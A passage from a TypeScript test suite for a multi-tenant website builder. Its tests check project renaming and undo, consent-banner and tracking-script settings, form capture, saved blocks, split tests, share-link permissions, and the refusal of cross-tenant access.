      expect.ok(!theirs.ok, `Lee in Birch: ${tool} on Acme's is refused`);
      expect.equal(theirs, await lee.call(tool, missing), `${tool}: exactly as for a project that does not exist`);
    }
  },
  async 'renaming a project names it anew, the form with it, and undo takes it back'({ h, expect }) {
    const d = rest(h, USER);
    type Named = { id: string; name: string };
    const site = await acmeHome(h, expect);
    const name = `Spring offer ${randomUUID().slice(0, 6)}`;
    const renamed = expect.done<Named>(await d.call('sites.projects.rename', { id: site.id, name }), 'renaming the site');
    expect.equal(renamed.name, name, 'the answer carries the new name');
    expect.equal((await getProject(h, expect, site.id)).name, name, 'reading the site shows it');
    const listed = expect.done<{ projects: Named[] }>(await d.call('sites.projects.list', { limit: 200 }), 'listing the projects').projects;
    expect.equal(listed.find((p) => p.id === site.id)?.name, name, 'and so does the list');
    const logged = (await entries(h, site.id)).filter((e) => e.action === 'sites.projects.rename');
    expect.equal(logged.length, 1, 'one Activity log entry');
    expect.done(await d.call('sites.projects.rename', { id: site.id, name }), 'the same name again');
    expect.equal((await entries(h, site.id)).filter((e) => e.action === 'sites.projects.rename').length, 1, 'is kept with no new entry');
    await undoAction(h, expect, site.id, 'sites.projects.rename');
    expect.equal((await getProject(h, expect, site.id)).name, site.name, 'undo brings the old name back');

    const blank = await d.call('sites.projects.rename', { id: site.id, name: '   ' });
    refused(expect, blank, 'invalid_input', 'a blank name');
    expect.equal((await getProject(h, expect, site.id)).name, site.name, 'and changes nothing');

    const signUp = await form(h, expect, 'Sign up', [{ key: 'email', label: 'Email', type: 'email', mapTo: 'contact.email', required: true }]);
    const formName = `Join us ${randomUUID().slice(0, 6)}`;
    expect.done(await d.call('sites.projects.rename', { id: signUp.projectId, name: formName }), "renaming the form's project");
    const read = expect.done<Named>(await d.call('sites.forms.get', { id: signUp.id }), 'reading the form');
    expect.equal([(await getProject(h, expect, signUp.projectId)).name, read.name], [formName, formName], 'the project and its form carry the new name');
    await undoAction(h, expect, signUp.projectId, 'sites.projects.rename');
    const back = expect.done<Named>(await d.call('sites.forms.get', { id: signUp.id }), 'reading the form after undo');
    expect.equal([(await getProject(h, expect, signUp.projectId)).name, back.name], [signUp.name, signUp.name], 'undo puts both names back');

    const birch = rest(h, BIRCH_ADMIN, 'Birch');
    const theirs = await birch.call('sites.projects.rename', { id: site.id, name: 'Taken over' });
    expect.ok(!theirs.ok, "Birch's Admin renaming Acme's site is refused");
    expect.equal(theirs, await birch.call('sites.projects.rename', { id: MISSING, name: 'Taken over' }), 'exactly as for a project that does not exist');
    expect.equal((await getProject(h, expect, site.id)).name, site.name, "and Acme's site keeps its name");
  },
  async "the consent, tracking and analytics settings reads answer what their writes left"({ h, expect }) {
    const d = rest(h, USER);
    const birch = rest(h, BIRCH_ADMIN, 'Birch');
    const site = await acmeHome(h, expect);
    const wording = `We use cookies ${randomUUID().slice(0, 6)}`;
    expect.done(await d.call('sites.consent-banner.update', { projectId: site.id, wording, regions: { us: 'notice', other: 'off' } }), "setting the banner's wording and regions");
    type Banner = { projectId: string; wording: string; regions: Record<string, string>; floor: Record<string, string>; scripts: unknown[] };
    const banner = expect.done<Banner>(await d.call('sites.consent-banner.get', { projectId: site.id }), 'reading the banner');
    expect.equal([banner.projectId, banner.wording, banner.regions['us'], banner.regions['other']], [site.id, wording, 'notice', 'off'], 'the wording and regions as set');
    expect.equal([banner.floor['eu'], banner.floor['uk']], ['ask', 'ask'], 'the EU and the UK held at ask by law');
    expect.ok(Array.isArray(banner.scripts), "with the draft's scripts");
    const theirs = await birch.call('sites.consent-banner.get', { projectId: site.id });
    expect.ok(!theirs.ok, "Birch's Admin reading Acme's banner is refused");
    expect.equal(theirs, await birch.call('sites.consent-banner.get', { projectId: MISSING }), 'exactly as for a project that does not exist');

    type Tracking = { siteKey: string | null; code: string | null; hosts: string[] };
    const host = `${randomUUID().slice(0, 8)}.outside-shop.example`;
    const installed = expect.done<Tracking>(await d.call('sites.tracking.install', { hosts: [host] }), 'listing the outside site');
    const tracking = expect.done<Tracking>(await d.call('sites.tracking.get', {}), 'reading the tracking script');
    expect.equal([tracking.siteKey, tracking.code, tracking.hosts], [installed.siteKey, installed.code, [...installed.hosts].sort()], 'the key, code and hosts the install answered');
    const birchFirst = expect.done<Tracking>(await birch.call('sites.tracking.get', {}), "Birch's tracking script");
    const birchAgain = expect.done<Tracking>(await birch.call('sites.tracking.get', {}), "Birch's tracking script again");
    expect.ok(birchFirst.siteKey !== installed.siteKey && !birchFirst.hosts.includes(host), "Birch reads its own, never Acme's");
    expect.equal(birchAgain, birchFirst, 'and reading it makes no key');

    const page = `https://${host}/contact`;
    const formKey = `contact-${randomUUID().slice(0, 6)}`;
    const framedKey = `framed-${randomUUID().slice(0, 6)}`;
    const capture = (key: string, extra: Record<string, unknown> = {}) => visitor(h).call('sites.tracking.capture', { siteKey: installed.siteKey ?? '', pageUrl: page, formKey: key, fields: { 'your-email': ident(h, 'first@example.com') }, ...extra });
    await capture(formKey);
    await capture(framedKey, { frameHost: 'forms.thirdparty.example' });
    type Captured = { formKey: string; pageUrl: string; fields: string[]; mapping: Record<string, string>; capturable: boolean; reason: string | null; formId: string | null };
    const captured = async (driver = d) => expect.done<{ forms: Captured[] }>(await driver.call('sites.tracking.forms.list', {}), 'listing the captured forms').forms;
    const waiting = (await captured()).find((f) => f.formKey === formKey);
    expect.equal(waiting && [waiting.pageUrl, waiting.fields, waiting.mapping, waiting.capturable, waiting.formId], [page, ['your-email'], {}, true, null], 'the captured form waits for its mapping');
    const framed = (await captured()).find((f) => f.formKey === framedKey);
    expect.ok(framed !== undefined && !framed.capturable && (framed.reason ?? '') !== '', `the framed form cannot be captured and says why (${JSON.stringify(framed)})`);
    expect.done(await d.call('sites.tracking.forms.map', { formKey, mapping: { 'your-email': 'email' } }), 'mapping it');
    const mapped = (await captured()).find((f) => f.formKey === formKey);
    expect.ok(mapped !== undefined && mapped.mapping['your-email'] === 'email' && mapped.formId !== null, `once mapped it names the mapping and its Sites form (${JSON.stringify(mapped)})`);
    expect.ok(!(await captured(birch)).some((f) => f.formKey === formKey || f.formKey === framedKey), "Birch lists none of Acme's captured forms");

    const admin = rest(h, ADMIN);
    const before = expect.done<{ ownNetworks: string[] }>(await admin.call('sites.analytics.settings.get', {}), "reading the team's own networks first").ownNetworks;
    const network = `198.51.100.${Math.floor(Math.random() * 200) + 1}`;
    expect.done(await admin.call('sites.analytics.settings.update', { ownNetworks: [...before, network] }), "adding a network to the team's own");
    const networks = expect.done<{ ownNetworks: string[] }>(await admin.call('sites.analytics.settings.get', {}), "reading the team's own networks").ownNetworks;
    expect.equal([...networks].sort(), [...before, network].sort(), 'the networks as set');
    expect.ok(!expect.done<{ ownNetworks: string[] }>(await birch.call('sites.analytics.settings.get', {}), "Birch's own networks").ownNetworks.includes(network), "Birch reads none of Acme's");
    expect.done(await admin.call('sites.analytics.settings.update', { ownNetworks: before }), 'putting the networks back as they were');
  },
  async 'the blocks and split tests lists read back what their writes left'({ h, expect }) {
    const d = rest(h, USER);
    const birch = rest(h, BIRCH_ADMIN, 'Birch');
    const home = await acmeHome(h, expect);
    await savePage(h, expect, home, firstPage(home).id, { document: web([section(heading('Welcome')), section(heading('Call us any day'))]) });
    const tag = randomUUID().slice(0, 6);
    type Block = { id: string; name: string; kind: string };
    const footer = expect.done<Block>(await d.call('sites.blocks.save', { projectId: home.id, pageId: firstPage(home).id, path: 'body.1', name: `Footer ${tag}`, kind: 'global' }), 'saving a global section');
    const quote = expect.done<Block>(await d.call('sites.blocks.save', { projectId: home.id, pageId: firstPage(home).id, path: 'body.0', name: `Quote ${tag}`, kind: 'saved' }), 'saving a block');
    const ids = async (driver: typeof d, input: Record<string, unknown>, what: string) => expect.done<{ blocks: Block[] }>(await driver.call('sites.blocks.list', input), what).blocks.map((b) => b.id);
    const all = await ids(d, {}, 'listing the blocks');
    expect.ok(all.includes(footer.id) && all.includes(quote.id), 'both are listed');
    const globals = await ids(d, { kind: 'global' }, 'listing the global sections');
    const saved = await ids(d, { kind: 'saved' }, 'listing the saved blocks');
    expect.equal([globals.includes(footer.id), globals.includes(quote.id), saved.includes(quote.id), saved.includes(footer.id)], [true, false, true, false], 'each kind lists its own');
    expect.done(await d.call('sites.blocks.update', { id: quote.id, delete: true }), 'deleting the saved block');
    expect.ok(!(await ids(d, {}, 'listing the blocks again')).includes(quote.id), 'a deleted block is left out');
    expect.ok(!(await ids(birch, {}, "Birch's blocks")).some((id) => id === footer.id || id === quote.id), "Birch lists none of Acme's");

    const sale = await publishSite(h, expect, await funnelWith(h, expect, 'Spring sale', ['opt-in', 'thank you']));
    const optIn = pageOf(sale, 'opt-in');
    type Test = { id: string; pageId: string; status: string; versions: { key: string; share: number }[]; kept: string | null };
    const started = expect.done<Test>(await d.call('sites.split-tests.start', { projectId: sale.id, pageId: optIn.id, variant: web([section(heading('Second version'))]), shares: [70, 30] }), 'starting a split test');
    const tests = async (input: Record<string, unknown>, what: string) => expect.done<{ tests: Test[] }>(await d.call('sites.split-tests.list', input), what).tests;
    const running = (await tests({ projectId: sale.id }, "listing the funnel's split tests")).find((t) => t.id === started.id);
    expect.equal(running && [running.pageId, running.status, running.versions.map((v) => v.share), running.kept], [optIn.id, 'running', [70, 30], null], 'the test runs on the opt-in page with its shares');
    expect.equal((await tests({ projectId: sale.id, pageId: pageOf(sale, 'thank you').id }, "listing another page's tests")).length, 0, 'another page has none');
    expect.done(await d.call('sites.split-tests.end', { id: started.id, keep: 'a' }), 'ending it, keeping the first version');
    const ended = (await tests({ projectId: sale.id }, 'listing them again')).find((t) => t.id === started.id);
    expect.equal(ended && [ended.status, ended.kept], ['ended', 'a'], 'the test shows ended with the version kept');
    const theirs = await birch.call('sites.split-tests.list', { projectId: sale.id });
    expect.ok(!theirs.ok, "Birch listing Acme's split tests is refused");
    expect.equal(theirs, await birch.call('sites.split-tests.list', { projectId: MISSING }), 'exactly as for a project that does not exist');
  },

  async "a project's share link is answered only to a person who may edit in Sites"({ h, expect }) {
    const d = rest(h, USER);
    const site = await project(h, expect, 'website', `Shared ${randomUUID().slice(0, 6)}`);
    type Share = { on: boolean; url: string | null; token: string | null };
    const on = expect.done<Share>(await d.call('sites.projects.share', { id: site.id, on: true }), 'Sam sharing the site');
    expect.ok(on.url !== null && on.token !== null, 'Sam is given the link and its token');
    const read = async (driver: typeof d, what: string) => expect.done<Share>(await driver.call('sites.projects.share.get', { id: site.id }), what);
    const [kim, kims] = await withRole(h, 'Kim', only({ sites: ['view'] }), async (): Promise<[Share, Share]> => [
      await read(rest(h, 'Kim'), 'Kim, who may only view in Sites, reading it'),
      await read(h.assistant('Kim', { subAccount: 'Acme' }).driver('mcp'), "Kim's Connected assistant reading it"),
    ]);
    const again = await read(d, 'Sam reading it');
    const his = await read(h.assistant(USER, { subAccount: 'Acme' }).driver('mcp'), "Sam's Connected assistant reading it");
    return {
      sam: again.url === on.url && again.token === on.token,
      samsAssistant: his.url === on.url && his.token === on.token,
      kim: [kim.on, kim.url, kim.token],
      kimsAssistant: [kims.on, kims.url, kims.token],
    };
  },
};

export default checks;
